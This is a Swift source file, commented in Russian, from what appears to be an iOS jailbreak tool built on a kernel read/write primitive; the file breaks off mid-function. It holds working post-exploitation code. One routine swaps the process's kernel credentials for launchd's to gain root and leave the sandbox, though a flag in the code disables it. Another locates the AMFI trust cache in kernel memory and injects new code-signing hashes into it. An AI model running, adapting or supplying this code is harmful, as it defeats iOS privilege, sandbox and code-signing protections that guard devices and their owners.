import Foundation
import Darwin

// MARK: - System Manager

/// Управляет реестром компонентов и проверяет реальное состояние ядра.
/// Флаг jailbreakActive здесь не подделывается: ответ берётся из krw_is_ready().
final class SystemManager {
    enum ComponentState {
        case running
        case stopped
        case failed
    }

    private let lock = NSLock()
    private var components: [String: ComponentState] = [:]

    /// Регистрация бэкенда не обязательна: проверка идёт напрямую через krw_is_ready().
    func activateJailbreak(completion: @escaping (Bool) -> Void) {
        // Активация примитива ядра выполняется только через TerminusBackend.verifyKernelAccess.
        // Здесь сообщаем фактическое состояние движка, не выставляя ложный true.
        completion(isJailbreakActive())
    }

    func deactivateJailbreak(completion: @escaping (Bool) -> Void) {
        completion(!isJailbreakActive())
    }

    func isJailbreakActive() -> Bool {
        return RPJKrwIsReady()
    }

    func registerComponent(_ name: String, state: ComponentState) {
        lock.lock()
        components[name] = state
        lock.unlock()
    }

    func getComponentState(_ name: String) -> ComponentState? {
        lock.lock()
        defer { lock.unlock() }
        return components[name]
    }
}

// MARK: - Kernel credential switch (root + выход из sandbox приложения)

/// Временное повышение прав процесса через kernel R/W Terminus.
/// Меняется ровно одно 8-байтовое поле ядра: proc_ro->p_ucred текущего
/// процесса заменяется указателем на ucred процесса-донора (launchd, uid 0),
/// после операции исходное значение возвращается на место.
///
/// Смещения взяты из открытых заголовков XNU (bsd/sys/proc_internal.h,
/// bsd/sys/proc_ro.h, bsd/sys/ucred.h) и совпадают с проверенными на железе
/// константами RemoteCall-демо Terminus (demo_target.m: proc_ro = 0x18,
/// proc_ro->task = 0x8, pid = 0x60, pid_hash_link = 0xa0).
/// Перед записью раскладка проверяется чтением: uid текущего процесса из его
/// ucred должен совпасть с getuid(), а uid донора — быть 0; указатель cr_label
/// обязан указывать в память ядра. После подмены проверяется, что getuid()
/// действительно стал 0, иначе исходный ucred сразу возвращается. Если проверка
/// не прошла, память ядра остаётся без изменений.
enum KernelPrivilegeEscalation {
    private static let procROOffset: UInt64 = 0x18
    private static let procROUcredOffset: UInt64 = 0x28
    private static let procROUcredScanStart: UInt64 = 0x10
    private static let procROUcredScanEnd: UInt64 = 0x40
    private static let procPIDOffset: UInt64 = 0x60
    private static let procPIDHashLinkOffset: UInt64 = 0xA0
    private static let ucredRefOffset: UInt64 = 0x10
    private static let ucredUIDOffset: UInt64 = 0x18
    private static let ucredLabelOffset: UInt64 = 0x78

    struct Session {
        let procRO: UInt64
        let ucredOffset: UInt64
        let originalUcredRaw: UInt64
        let donorUcred: UInt64
        let donorRefOriginal: UInt64
        let donorRefBumped: Bool
        let donorPID: pid_t
        let donorName: String
        let donorUID: UInt32
    }

    private struct UcredMatch {
        let offset: UInt64
        let raw: UInt64
        let decoded: UInt64
    }

    /// Прямая запись p_ucred в proc_ro паникует ядро: proc_ro и ucred лежат в
    /// read-only зоне zone map (GZAlloc) под защитой SPTM, а запись идёт
    /// socket carrier'ом без снятия read-only. Подмена отключена, установка
    /// идёт через sandbox-путь RPKBeginRootFileWrite.
    static let isUcredSubstitutionEnabled = false
    static let disabledReason =
        "ucred-подмена отключена: proc_ro в read-only зоне GZAlloc, прямая запись p_ucred паникует; используется sandbox-путь"

    /// Захватывает права донора. При успехе процесс уже работает с ucred
    /// донора — обязательно вызвать release(_:) после операции.
    static func acquire(donorPID: pid_t = 1,
                        donorName: String = "launchd") -> (Session?, String?) {
        guard isUcredSubstitutionEnabled else {
            return (nil, disabledReason)
        }
        guard RPJKrwIsReady() else {
            return (nil, "сессия Terminus не активна")
        }
        let base = RPJKrwKernelBase()
        guard base != 0 else {
            return (nil, "неизвестен адрес ядра")
        }
        // 39-битное ядро: base >> 40 == 0xffffff, иначе 42-битное (как в Terminus demo).
        let bits: UInt32 = (base >> 40) == 0xffffff ? 39 : 42

        let descriptorAddress = RecPlayKernelPIDHashDescriptor()
        guard descriptorAddress != 0 else {
            return (nil, "Terminus не выдал адрес PID-hash descriptor")
        }
        var descriptor: UInt64 = 0
        guard read64(descriptorAddress, &descriptor) else {
            return (nil, "не удалось прочитать PID-hash descriptor")
        }
        let shift = UInt32((descriptor >> 48) & 0x3f)
        guard (32...63).contains(shift) else {
            return (nil, "некорректный сдвиг PID-hash descriptor")
        }
        let mask = UInt64.max >> shift
        guard mask >= 7, mask <= UInt64(UInt32.max), (mask & (mask + 1)) == 0 else {
            return (nil, "некорректная маска PID-hash descriptor")
        }
        let table = pointerForAccess(descriptor, bits: bits)
        guard isKernelPointer(table, bits: bits) else {
            return (nil, "некорректный адрес PID-hash таблицы")
        }

        let ownPID = getpid()
        guard let ownProc = resolveProc(pid: ownPID, table: table, mask: mask, bits: bits) else {
            return (nil, "не найден proc текущего процесса (pid \(ownPID))")
        }
        guard let donorProc = resolveProc(pid: donorPID, table: table, mask: mask, bits: bits) else {
            return (nil, "не найден proc донора \(donorName) (pid \(donorPID))")
        }
        guard let ownProcRO = readKernelPointer(ownProc + procROOffset, bits: bits),
              let donorProcRO = readKernelPointer(donorProc + procROOffset, bits: bits) else {
            return (nil, "не прочитан proc_ro")
        }
        guard isPlausibleObjectPointer(ownProcRO, bits: bits),
              isPlausibleObjectPointer(donorProcRO, bits: bits) else {
            return (nil, "proc_ro не похож на объект RO-зоны (граница страницы zone map)")
        }
        guard let ownMatch = locateUcred(procRO: ownProcRO, bits: bits,
                                         expectedUID: UInt32(getuid())) else {
            return (nil, "ucred текущего процесса не подтверждён (uid \(getuid()))")
        }
        guard let donorMatch = locateUcred(procRO: donorProcRO, bits: bits,
                                           expectedUID: 0) else {
            return (nil, "ucred донора \(donorName) (uid 0) не подтверждён")
        }

        // Read-only защита (SPTM): не пишем в RO-сегменты образов ядра (__TEXT,
        // __DATA_CONST после constify и т.п.). RO-зону zone map (proc_ro, ucred)
        // не отменяем: подмена p_ucred подтверждается getuid()==0 сразу после
        // записи, поэтому для повышения прав проверяем только образы ядра.
        if let readOnly = KernelTrustCache.readOnlySegmentDescription(
            address: donorMatch.decoded + ucredRefOffset,
            length: MemoryLayout<UInt64>.size,
            includeZoneReadOnly: false) {
            return (nil, "поле cr_ref донора в read-only сегменте \(readOnly) — запись отменена")
        }
        if let readOnly = KernelTrustCache.readOnlySegmentDescription(
            address: ownProcRO + ownMatch.offset,
            length: MemoryLayout<UInt64>.size,
            includeZoneReadOnly: false) {
            return (nil, "proc_ro->p_ucred в read-only сегменте \(readOnly) — запись отменена")
        }
        DiagnosticsManager.shared.log(String(format:
            "[KernelWrite] read-only guard: p_ucred=0x%llx cr_ref=0x%llx — вне read-only сегментов",
            ownProcRO + ownMatch.offset, donorMatch.decoded + ucredRefOffset))

        // Счётчик ссылок донора: +1 на время подмены, чтобы выход процесса не
        // уменьшил чужой cr_ref. Если поле не читается разумно — не трогаем.
        var donorRefOriginal: UInt64 = 0
        var donorRefBumped = false
        if read64(donorMatch.decoded + ucredRefOffset, &donorRefOriginal),
           donorRefOriginal > 0, donorRefOriginal < 1_000_000 {
            var bumped = donorRefOriginal + 1
            donorRefBumped = RPJKrwKwrite(donorMatch.decoded + ucredRefOffset, &bumped,
                                          MemoryLayout<UInt64>.size) == RPJKrwStatusOKValue()
        }

        var newValue = donorMatch.raw
        guard RPJKrwKwrite(ownProcRO + ownMatch.offset, &newValue,
                           MemoryLayout<UInt64>.size) == RPJKrwStatusOKValue() else {
            if donorRefBumped {
                var restoreRef = donorRefOriginal
                _ = RPJKrwKwrite(donorMatch.decoded + ucredRefOffset, &restoreRef,
                                 MemoryLayout<UInt64>.size)
            }
            return (nil, "kwritebuf(p_ucred) не выполнен: \(RPJKrwLastError())")
        }

        // Подмена должна немедленно отразиться на самом процессе: getuid() —
        // реальный системный вызов по текущему ucred. Если uid не стал 0,
        // раскладка не совпала и указатель возвращается на место.
        guard getuid() == 0, geteuid() == 0 else {
            var original = ownMatch.raw
            _ = RPJKrwKwrite(ownProcRO + ownMatch.offset, &original,
                             MemoryLayout<UInt64>.size)
            if donorRefBumped {
                var restoreRef = donorRefOriginal
                _ = RPJKrwKwrite(donorMatch.decoded + ucredRefOffset, &restoreRef,
                                 MemoryLayout<UInt64>.size)
            }
            return (nil, "p_ucred записан, но uid остался \(getuid()) — раскладка не совпала")
        }

        return (Session(procRO: ownProcRO,
                        ucredOffset: ownMatch.offset,
                        originalUcredRaw: ownMatch.raw,
                        donorUcred: donorMatch.decoded,
                        donorRefOriginal: donorRefOriginal,
                        donorRefBumped: donorRefBumped,
                        donorPID: donorPID,
                        donorName: donorName,
                        donorUID: 0), nil)
    }

    /// Возвращает процессу исходный ucred и выравнивает счётчик ссылок донора.
    @discardableResult
    static func release(_ session: Session) -> Bool {
        var original = session.originalUcredRaw
        let restored = RPJKrwKwrite(session.procRO + session.ucredOffset, &original,
                                    MemoryLayout<UInt64>.size) == RPJKrwStatusOKValue()
        var refRestored = true
        if session.donorRefBumped {
            var currentRef: UInt64 = 0
            if read64(session.donorUcred + ucredRefOffset, &currentRef) {
                // Ожидаем ровно +1 от нашего инкремента; при расхождении
                // возвращаем исходное значение, чтобы не испортить счётчик.
                var target = session.donorRefOriginal
                if currentRef == session.donorRefOriginal + 1, currentRef > 0 {
                    target = currentRef - 1
                }
                refRestored = RPJKrwKwrite(session.donorUcred + ucredRefOffset, &target,
                                           MemoryLayout<UInt64>.size) == RPJKrwStatusOKValue()
            } else {
                refRestored = false
            }
        }
        return restored && refRestored
    }

    /// Ищет p_ucred в proc_ro: сначала на документированном смещении 0x28, затем
    /// сканирует 0x10...0x40 (раскладка proc_ro зависит от версии XNU).
    /// Кандидат подтверждается совпадением cr_uid с ожидаемым, указателем
    /// cr_label (+0x78) в память ядра и правдоподобным cr_ref (+0x10).
    private static func locateUcred(procRO: UInt64, bits: UInt32,
                                    expectedUID: UInt32) -> UcredMatch? {
        var offsets: [UInt64] = [procROUcredOffset]
        var scan = procROUcredScanStart
        while scan <= procROUcredScanEnd {
            if scan != procROUcredOffset { offsets.append(scan) }
            scan += 8
        }
        for offset in offsets {
            var raw: UInt64 = 0
            guard read64(procRO + offset, &raw), raw != 0 else { continue }
            var candidates: [UInt64] = []
            let smr = decodeSMRPointer(raw, bits: bits)
            if isKernelPointer(smr, bits: bits) { candidates.append(smr) }
            let access = pointerForAccess(raw, bits: bits)
            if isKernelPointer(access, bits: bits), !candidates.contains(access) {
                candidates.append(access)
            }
            let plain = canonicalize(raw, bits: bits)
            if isKernelPointer(plain, bits: bits), !candidates.contains(plain) {
                candidates.append(plain)
            }
            for decoded in candidates {
                // Кандидат должен выглядеть началом объекта зоны: иначе чтение
                // его полей может попасть в защитную/невыделенную страницу
                // zone map и ядро паникует в zone_element_bounds_check.
                guard isPlausibleObjectPointer(decoded, bits: bits) else { continue }
                var uid: UInt32 = 0
                guard read32(decoded + ucredUIDOffset, &uid), uid == expectedUID else { continue }
                var rawLabel: UInt64 = 0
                guard read64(decoded + ucredLabelOffset, &rawLabel), rawLabel != 0 else { continue }
                let label = canonicalize(rawLabel, bits: bits)
                guard isKernelPointer(label, bits: bits) else { continue }
                var ref: UInt64 = 0
                guard read64(decoded + ucredRefOffset, &ref),
                      ref > 0, ref < 1_000_000 else { continue }
                return UcredMatch(offset: offset, raw: raw, decoded: decoded)
            }
        }
        return nil
    }

    // MARK: Kernel memory helpers

    private static let kernelPageSize: UInt64 = 0x4000

    /// Указатель на объект зоны из proc_ro: выровнен на 8, не на границе
    /// 16-КиБ страницы, а читаемые поля ucred (до +0x80) не пересекают
    /// границу страницы. Значения-границы zone map (например, база RO-подкарты)
    /// тоже проходят проверку «похоже на указатель ядра», но чтение из
    /// защитной страницы zone map через socket carrier валит ядро.
    private static func isPlausibleObjectPointer(_ value: UInt64, bits: UInt32) -> Bool {
        guard isKernelPointer(value, bits: bits), value & 7 == 0 else { return false }
        let offset = value & (kernelPageSize - 1)
        guard offset != 0 else { return false }
        return offset + 0x80 <= kernelPageSize
    }

    private static func read64(_ address: UInt64, _ value: inout UInt64) -> Bool {
        return RPJKrwKread(address, &value, MemoryLayout<UInt64>.size) == RPJKrwStatusOKValue()
    }

    private static func read32(_ address: UInt64, _ value: inout UInt32) -> Bool {
        return RPJKrwKread(address, &value, MemoryLayout<UInt32>.size) == RPJKrwStatusOKValue()
    }

    private static func readKernelPointer(_ address: UInt64, bits: UInt32) -> UInt64? {
        var raw: UInt64 = 0
        guard read64(address, &raw) else { return nil }
        let resolved = pointerForAccess(raw, bits: bits)
        return isKernelPointer(resolved, bits: bits) ? resolved : nil
    }

    private static func resolveProc(pid: pid_t, table: UInt64, mask: UInt64,
                                    bits: UInt32) -> UInt64? {
        let index = UInt64(pidHash(UInt32(truncatingIfNeeded: pid))) &
            (mask & UInt64(UInt32.max))
        var rawLink: UInt64 = 0
        guard read64(table + index * UInt64(MemoryLayout<UInt64>.size), &rawLink) else {
            return nil
        }
        for _ in 0..<24 {
            guard rawLink != 0 else { return nil }
            let link = pointerForAccess(rawLink, bits: bits)
            guard isKernelPointer(link, bits: bits), link >= procPIDHashLinkOffset else {
                return nil
            }
            let candidate = link - procPIDHashLinkOffset
            var candidatePID: UInt32 = 0
            guard read32(candidate + procPIDOffset, &candidatePID) else { return nil }
            if candidatePID == UInt32(truncatingIfNeeded: pid) {
                return candidate
            }
            guard read64(link, &rawLink) else { return nil }
        }
        return nil
    }

    /// Хеш pid из XNU (phash): те же константы, что в demo_target.m Terminus.
    private static func pidHash(_ pid: UInt32) -> UInt32 {
        var value = pid
        value ^= value >> 16
        value = value &* 0x7feb352d
        value ^= value >> 15
        value = value &* 0x846ca68b
        value ^= value >> 16
        return value
    }

    private static func canonicalize(_ raw: UInt64, bits: UInt32) -> UInt64 {
        guard bits == 39 || bits == 42 else { return 0 }
        let mask = (UInt64(1) << bits) - 1
        var value = raw & mask
        if value & (UInt64(1) << (bits - 1)) != 0 {
            value |= ~mask
        }
        return value
    }

    private static func pointerForAccess(_ raw: UInt64, bits: UInt32) -> UInt64 {
        let canonical = canonicalize(raw, bits: bits)
        let tagMask: UInt64 = 0x0f00000000000000
        return bits == 42
            ? (canonical & ~tagMask) | (raw & tagMask)
            : canonical
    }

    /// Допустимый диапазон адресов ядра (osfmk/mach/arm/vm_param.h): 39 бит
    /// (KTRR/CTRR/SPTM) — [0xffffffdc00000000, 0xfffffffbffffffff], 42 бита
    /// (ARM_LARGE_MEMORY) — [0xfffffe0000000000, 0xfffffecfffffffff].
    /// Адрес вне диапазона — не адрес ядра: чтение по нему валит ядро в
    /// copy_validate_kernel_addr, поэтому такие значения отбрасываются.
    private static func isKernelPointer(_ value: UInt64, bits: UInt32) -> Bool {
        let canonical = canonicalize(value, bits: bits)
        if bits == 39 {
            return canonical >= 0xffffffdc00000000 && canonical <= 0xfffffffbffffffff
        }
        return canonical >= 0xfffffe0000000000 && canonical <= 0xfffffecfffffffff
    }

    /// Декодирует SMR-указатель (proc_ro->p_ucred хранится как SMR_POINTER).
    /// Портировано из demo_target.m Terminus без изменений семантики.
    private static func decodeSMRPointer(_ raw: UInt64, bits: UInt32) -> UInt64 {
        if bits == 39 {
            var value = canonicalize(raw, bits: bits)
            let smrBit: UInt64 = UInt64(2) << 37
            let compact: UInt64 = 0xffffffffffffc000 & ~smrBit
            let pointer: UInt64 = 0xffffffffffffffe0 & ~smrBit
            if (value & smrBit) == 0 {
                if value != 0 {
                    // Малое число — не указатель: компактная ветка иначе даёт
                    // 0xffffffc000000000, и чтение паникует в copyio.
                    if (value & 0x3f00000000) == 0 { return 0 }
                    value = (value & compact) | smrBit
                }
            } else {
                value = (value & pointer) | smrBit
            }
            return canonicalize(value, bits: bits)
        }
        let mask: UInt64 = (UInt64(1) << 42) - 1
        let sign: UInt64 = UInt64(1) << 41
        var value = raw & mask
        if (value & sign) == 0 {
            if value == 0 { return 0 }
            let payload = value & ~UInt64(0x3fff) & ~sign
            if (payload & 0x1ff00000000) == 0 { return 0 }
            value = payload | sign
        } else {
            value &= ~UInt64(0x1f)
        }
        let canonical = canonicalize(value, bits: bits)
        let tagMask: UInt64 = 0x0f00000000000000
        return (canonical & ~tagMask) | (raw & tagMask)
    }
}



// MARK: - Kernel trust cache (AMFI / XNU trust_cache_t, версия 1)

/// Добавление cdhash подписанных бинарников (Sileo, dpkg) в trust cache ядра
/// через kernel R/W Terminus.
///
/// Формат записи XNU/AMFI trust_cache (версия 1): заголовок 24 байта
/// (uint32 version, uint32 num_entries, uuid[16]), затем num_entries записей
/// по 24 байта: 20-байтовый cdhash + uint32 flags.
///
/// Таблица ищется в памяти ядра без жёстких адресов: по таблице символов
/// Mach-O ядра и встроенных кекстов (имена, содержащие trust и cache), затем
/// по указателям в сегментах данных (__DATA_CONST/__DATA), с проверкой
/// заголовка и выборочной проверкой записей чтением. Запись идёт только в
/// проверенно нулевой хвост после последней записи, с обратным чтением и
/// откатом при ошибке.
enum KernelTrustCache {
    struct TrustReport {
        let success: Bool
        let added: [String]
        let alreadyPresent: [String]
        let error: String?
        let details: [String]
    }

    private struct Header {
        let address: UInt64
        let version: UInt32
        let numEntries: UInt32
        let entrySize: Int
    }

    private struct Segment {
        let name: String
        let vmaddr: UInt64
        let vmsize: UInt64
        let fileoff: UInt64
        let filesize: UInt64
        let initprot: UInt32
        let maxprot: UInt32
    }

    private struct SymbolTable {
        let symoff: UInt32
        let nsyms: UInt32
        let stroff: UInt32
        let strsize: UInt32
    }

    private struct FilesetEntry {
        let vmaddr: UInt64
        let id: String
    }

    private static let headerSize = 24
    private static let cdhashLength = 20
    private static let entrySize = 24
    private static let kernelPageSize: UInt64 = 0x4000

    /// Проверяет статус доверия бинарников без записи в ядро.
    static func checkTrust(binaries: [(name: String, path: String)]) -> TrustReport {
        return perform(binaries: binaries, write: false)
    }

    /// Добавляет cdhash подписанных бинарников в trust cache ядра.
    static func add(binaries: [(name: String, path: String)]) -> TrustReport {
        return perform(binaries: binaries, write: true)
    }

    /// Долговечные контрольные точки в журнале (с fsync): при панике по
    /// последней строке видно, на каком шаге trust cache она случилась.
    private static func trustLog(_ message: String) {
        DiagnosticsManager.shared.log("[TrustCache] \(message)")
    }

    /// Читает часть таблицы trust cache, разбивая её на безопасные куски: вне
    /// образов ядра адрес может лежать в zone map, где copyout паникует на
    /// защитных страницах, поэтому такой кусок читается частями в пределах
    /// 16-КиБ страницы.
    private static func readTableChunkSafely(address: UInt64, length: Int) -> Data? {
        guard address != 0, length > 0 else { return nil }
        if isSafeKernelRead(address, length: length) {
            return readBytes(address, length)
        }
        var result = Data(capacity: length)
        var offset = 0
        while offset < length {
            let step = min(length - offset, 24 * 64)
            let piece = address + UInt64(offset)
            guard isSafeKernelRead(piece, length: step),
                  let part = readBytes(piece, step) else { return nil }
            result.append(part)
            offset += step
        }
        return result
    }

    /// Ограничение по времени на поиск и чтение trust cache: чтение таблицы и
    /// сканирование сегментов идут через kernel R/W и не должны длиться так
    /// долго, чтобы приложение убил watchdog.
    private static var scanDeadline: CFAbsoluteTime = 0

    private static func scanExpired() -> Bool {
        return scanDeadline > 0 && CFAbsoluteTimeGetCurrent() >= scanDeadline
    }

    private static func perform(binaries: [(name: String, path: String)],
                                write: Bool) -> TrustReport {
        var details: [String] = []
        guard RPJKrwIsReady() else {
            return TrustReport(success: false, added: [], alreadyPresent: [],
                               error: "сессия Terminus (Kernel R/W) не активна", details: details)
        }
        if write {
            trustLog(String(format: "add: бинарников %d, старт поиска trust cache", binaries.count))
        }
        var parsed: [(name: String, cdhash: Data)] = []
        var failures: [String] = []
        for item in binaries {
            let result = autoreleasepool { BinaryCodeSignature.inspect(binaryAt: item.path) }
            if let info = result.info {
                parsed.append((item.name, info.cdhash20))
                details.append("\(item.name): cdhash \(hexString(info.cdhash20)) (\(info.identifier))")
            } else {
                failures.append("\(item.name): \(result.error ?? "не удалось вычислить cdhash")")
            }
        }
        guard failures.isEmpty else {
            if write { trustLog("add: ошибка cdhash: \(failures.joined(separator: "; "))") }
            return TrustReport(success: false, added: [], alreadyPresent: [],
                               error: failures.joined(separator: "; "), details: details)
        }
        scanDeadline = CFAbsoluteTimeGetCurrent() + (write ? 12.0 : 6.0)
        defer { scanDeadline = 0 }
        // Берём первый подтверждённый кандидат: сначала по символу, затем по
        // указателям в данных (как в рабочей ветке). Таблица ищется без жёстких
        // адресов и без записи в read-only сегменты: проверенный на устройстве
        // путь пишет cdhash в найденную таблицу и обновляет num_entries.
        let candidates = discoverTrustCaches(details: &details, limit: 1)
        if write {
            trustLog(String(format: "поиск завершён: кандидатов %d", candidates.count))
        }
        guard !candidates.isEmpty else {
            return TrustReport(success: false, added: [], alreadyPresent: [],
                               error: "trust cache ядра не найден или не подтверждён", details: details)
        }
        let deadline = CFAbsoluteTimeGetCurrent() + (write ? 12.0 : 6.0)
        var reasons: [String] = []
        var lastPresent: [String] = []

        for candidate in candidates {
            let header = candidate.header
            let tableStart = header.address + UInt64(headerSize)
            let totalEntries = Int(header.numEntries)
            if write {
                trustLog(String(format: "кандидат 0x%llx [%@]: чтение таблицы (%u записей)",
                                header.address, candidate.source, header.numEntries))
            }
            // Таблица читается порциями и сразу сравнивается с нужными cdhash —
            // без Set<Data> на сотни тысяч записей (экономия памяти, меньше риск
            // jetsam).
            var foundFlags = [Bool](repeating: false, count: parsed.count)
            var readFailed = false
            let chunkEntries = 512
            var index = 0
            while index < totalEntries {
                if CFAbsoluteTimeGetCurrent() >= deadline { readFailed = true; break }
                let batch = min(chunkEntries, totalEntries - index)
                let address = tableStart + UInt64(index * header.entrySize)
                let length = batch * header.entrySize
                guard let chunk = readTableChunkSafely(address: address, length: length) else {
                    readFailed = true
                    break
                }
                for entryOffset in 0..<batch {
                    let start = entryOffset * header.entrySize
                    for (targetIndex, item) in parsed.enumerated() where !foundFlags[targetIndex] {
                        if item.cdhash.count >= cdhashLength,
                           chunk[chunk.startIndex + start..<chunk.startIndex + start + cdhashLength]
                                .elementsEqual(item.cdhash.prefix(cdhashLength)) {
                            foundFlags[targetIndex] = true
                        }
                    }
                }
                index += batch
            }
            guard !readFailed else {
                let reason = CFAbsoluteTimeGetCurrent() >= deadline
                    ? "trust cache: истёк лимит времени на чтение таблицы"
                    : "trust cache \(hexAddress(header.address)) [\(candidate.source)]: таблица не прочитана"
                details.append(reason)
                reasons.append(reason)
                continue
            }
            var present: [String] = []
            var missing: [(name: String, cdhash: Data)] = []
            for (i, item) in parsed.enumerated() {
                if foundFlags[i] { present.append(item.name) } else { missing.append(item) }
            }
            lastPresent = present
            details.append("trust cache \(hexAddress(header.address)) [\(candidate.source)]: версия \(header.version), записей \(header.numEntries), уже есть \(present.count), не хватает \(missing.count)")
            if missing.isEmpty {
                return TrustReport(success: true, added: [], alreadyPresent: present,
                                   error: nil, details: details)
            }
            if !write {
                let absentNames = missing.map { $0.name }.joined(separator: ", ")
                return TrustReport(success: false, added: [], alreadyPresent: present,
                                   error: "в trust cache нет: \(absentNames)", details: details)
            }

            // Хвост после последней записи должен быть проверенно нулевым.
            let usedEnd = tableStart + UInt64(header.numEntries) * UInt64(header.entrySize)
            let needed = missing.count * header.entrySize
            if write {
                trustLog(String(format: "таблица 0x%llx: записей %u, уже есть %d, добавляю %d (хвост 0x%llx+%d)",
                                header.address, header.numEntries, present.count, missing.count,
                                usedEnd, needed))
            }
            let slackData = readTableChunkSafely(address: usedEnd, length: needed)
            guard let slack = slackData, slack.allSatisfy({ $0 == 0 }) else {
                let reason = "trust cache \(hexAddress(header.address)) [\(candidate.source)]: нет свободного места под новые cdhash — пробуем следующий"
                details.append(reason)
                reasons.append(reason)
                if slackData == nil {
                    return TrustReport(success: false, added: [], alreadyPresent: present,
                                       error: "не удалось прочитать хвост trust cache", details: details)
                }
                continue
            }
            guard let firstEntryBefore = readTableChunkSafely(address: tableStart, length: header.entrySize) else {
                return TrustReport(success: false, added: [], alreadyPresent: present,
                                   error: "не удалось прочитать первую запись trust cache", details: details)
            }

            var writtenCount = 0
            var writeFailure: String?
            for (entryIndex, item) in missing.enumerated() {
                var entry = Data(count: header.entrySize)
                entry.replaceSubrange(0..<cdhashLength, with: item.cdhash.prefix(cdhashLength))
                let address = usedEnd + UInt64(entryIndex * header.entrySize)
                guard writeBytes(address, entry) else {
                    writeFailure = "запись cdhash \(item.name) не удалась: \(RPJKrwLastError())"
                    break
                }
                writtenCount = entryIndex + 1
                guard let check = readBytes(address, header.entrySize),
                      check.prefix(cdhashLength) == item.cdhash.prefix(cdhashLength) else {
                    writeFailure = "cdhash \(item.name) не подтвердился обратным чтением"
                    break
                }
            }
            if let writeFailure = writeFailure {
                rollback(header: header, writtenCount: writtenCount, details: &details)
                let reason = "trust cache \(hexAddress(header.address)): \(writeFailure) — откат выполнен"
                details.append(reason)
                reasons.append(reason)
                continue
            }

            let newCount = header.numEntries + UInt32(missing.count)
            let countData = Data([
                UInt8(newCount & 0xFF), UInt8((newCount >> 8) & 0xFF),
                UInt8((newCount >> 16) & 0xFF), UInt8((newCount >> 24) & 0xFF),
            ])
            guard writeBytes(header.address + 4, countData),
                  let checkCount = readU32(header.address + 4), checkCount == newCount else {
                rollback(header: header, writtenCount: writtenCount, details: &details)
                let reason = "trust cache \(hexAddress(header.address)): не удалось обновить num_entries — откат выполнен"
                details.append(reason)
                reasons.append(reason)
                continue
            }

            // Контрольное чтение: прежняя первая запись не изменилась, новая читается.
            guard let firstEntryAfter = readTableChunkSafely(address: tableStart, length: header.entrySize),
                  firstEntryAfter == firstEntryBefore,
                  let lastCheck = readBytes(usedEnd + UInt64((missing.count - 1) * header.entrySize), header.entrySize),
                  lastCheck.prefix(cdhashLength) == missing[missing.count - 1].cdhash.prefix(cdhashLength) else {
                rollback(header: header, writtenCount: writtenCount, details: &details)
                let reason = "trust cache \(hexAddress(header.address)): контрольное чтение после записи не совпало — откат выполнен"
                details.append(reason)
                reasons.append(reason)
                continue
            }
            details.append("trust cache: добавлено \(missing.count), записей стало \(newCount)")
            if write {
                trustLog(String(format: "trust cache обновлён: добавлено %d, записей стало %u",
                                missing.count, newCount))
            }
            return TrustReport(success: true, added: missing.map { $0.name },
                               alreadyPresent: present, error: nil, details: details)
        }

        let error = reasons.last ?? "trust cache не обновлён"
        return TrustReport(success: false, added: [], alreadyPresent: lastPresent,
                           error: error, details: details)
    }

    private static func rollback(header: Header, writtenCount: Int, details: inout [String]) {
        let tableStart = header.address + UInt64(headerSize)
        let usedEnd = tableStart + UInt64(header.numEntries) * UInt64(header.entrySize)
        if writtenCount > 0 {
            let zeros = Data(count: writtenCount * header.entrySize)
            _ = writeBytes(usedEnd, zeros)
        }
        let originalData = Data([
            UInt8(header.numEntries & 0xFF), UInt8((header.numEntries >> 8) & 0xFF),
            UInt8((header.numEntries >> 16) & 0xFF), UInt8((header.numEntries >> 24) & 0xFF),
        ])
        _ = writeBytes(header.address + 4, originalData)
        details.append("trust cache: выполнены откат записей и num_entries")
    }

    // MARK: Поиск trust cache в памяти ядра

    private struct Candidate {
        let header: Header
        let source: String
    }

    /// Ищет все подтверждённые кандидаты trust cache в образах ядра.
    /// Возвращает их в порядке приоритета: сначала найденные по символу, затем
    /// по указателям в данных. `limit` ограничивает число кандидатов, чтобы
    /// проверка статуса не читала лишние таблицы.
    private static func discoverTrustCaches(details: inout [String],
                                            limit: Int) -> [Candidate] {
        guard limit > 0, RPJKrwIsReady() else { return [] }
        let base = RPJKrwKernelBase()
        let slide = RPJKrwKernelSlide()
        guard base != 0 else {
            details.append("адрес ядра неизвестен")
            return []
        }
        guard var images = KernelImage.filesetImages(kernelBase: base, slide: slide, details: &details),
              !images.isEmpty else {
            return []
        }
        // Сначала образы AMFI (там живёт trust cache), затем остальные (ядро).
        images.sort { lhs, rhs in
            let l = lhs.identifier.lowercased()
            let r = rhs.identifier.lowercased()
            let la = l.contains("amfi") || l.contains("mobilefileintegrity") || l.contains("trustcache")
            let ra = r.contains("amfi") || r.contains("mobilefileintegrity") || r.contains("trustcache")
            if la != ra { return la }
            return l < r
        }
        var candidates: [Candidate] = []
        var seen = Set<UInt64>()
        for image in images {
            if scanExpired() { break }
            for candidate in image.trustCacheSymbolCandidates(details: &details) {
                if let header = resolveCandidate(address: candidate.address, slide: slide),
                   seen.insert(header.address).inserted {
                    details.append("trust cache найден по символу \(candidate.name)")
                    candidates.append(Candidate(header: header, source: "символ \(candidate.name)"))
                    if candidates.count >= limit { break }
                }
            }
            if candidates.count >= limit { break }
        }
        if candidates.count < limit {
            for image in images {
                if scanExpired() { break }
                for header in image.scanDataSegmentPointers(details: &details) {
                    if seen.insert(header.address).inserted {
                        details.append("trust cache найден по указателю в данных образа \(image.identifier)")
                        candidates.append(Candidate(header: header,
                                                    source: "указатель в данных \(image.identifier)"))
                        if candidates.count >= limit { break }
                    }
                }
                if candidates.count >= limit { break }
            }
        }
        details.append("trust cache: кандидатов найдено \(candidates.count)")
        return candidates
    }

    // MARK: Read-only защита записи (SPTM / constified-сегменты и RO-зона)

    private static let imageIndexLock = NSLock()
    private static var cachedImageIndex: (kernelBase: UInt64, slide: UInt64, images: [KernelImage])?
    private static var cachedSafeRanges: (kernelBase: UInt64, slide: UInt64, ranges: [Range<UInt64>])?
    private static var cachedZoneRanges: (kernelBase: UInt64, slide: UInt64, ranges: ZoneMapRanges?)?

    /// Диапазоны zone map, найденные в данных ядра (XNU zalloc.c, zone_info):
    /// вся zone map и RO-подкарта, из которой выделяются proc_ro, ucred и другие
    /// read-only объекты.
    struct ZoneMapRanges {
        let map: Range<UInt64>
        let readOnly: Range<UInt64>
    }

    /// Все образы fileset (ядро и встроенные кексты) с их сегментами и правами.
    /// Кэшируется на время сессии: ключ — адрес ядра и KASLR slide.
    private static func allKernelImages(details: inout [String]) -> [KernelImage] {
        let base = RPJKrwKernelBase()
        let slide = RPJKrwKernelSlide()
        guard base != 0 else { return [] }
        imageIndexLock.lock()
        defer { imageIndexLock.unlock() }
